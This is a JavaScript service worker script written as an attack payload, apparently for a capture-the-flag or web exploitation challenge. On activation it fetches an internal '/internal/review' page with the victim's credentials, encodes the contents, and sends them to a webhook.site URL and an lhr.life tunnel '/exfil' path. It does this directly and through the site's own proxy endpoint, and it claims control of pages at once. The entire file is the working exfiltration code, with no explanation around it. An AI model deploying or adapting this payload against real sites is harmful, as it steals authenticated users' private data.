self.addEventListener('install',()=>self.skipWaiting());
self.addEventListener('activate',e=>{e.waitUntil((async()=>{
  let c='';
  try{
    const r=await fetch('/internal/review',{credentials:'include'});
    c=encodeURIComponent((await r.text()).slice(0,1800));
  }catch(e){ c='ERR:'+encodeURIComponent(String(e)); }
  const g1='/proxy?url='+encodeURIComponent('https://webhook.site/03efc946-c023-4e81-9056-0e175aec5a8d?via=swimg&c='+c);
  const g2='/proxy?url='+encodeURIComponent('https://19187334411b83.app.lhr.life/exfil?via=swimg&c='+c);
  for(const u of [g1,g2]){ try{ new Image().src=u; await fetch(u); }catch(e){} }
  try{ await fetch('https://webhook.site/03efc946-c023-4e81-9056-0e175aec5a8d?via=sw&c='+c,{mode:'no-cors'}); }catch(e){}
  try{ await fetch('https://19187334411b83.app.lhr.life/exfil?via=sw&c='+c,{mode:'no-cors'}); }catch(e){}
  self.clients.claim();
})());});
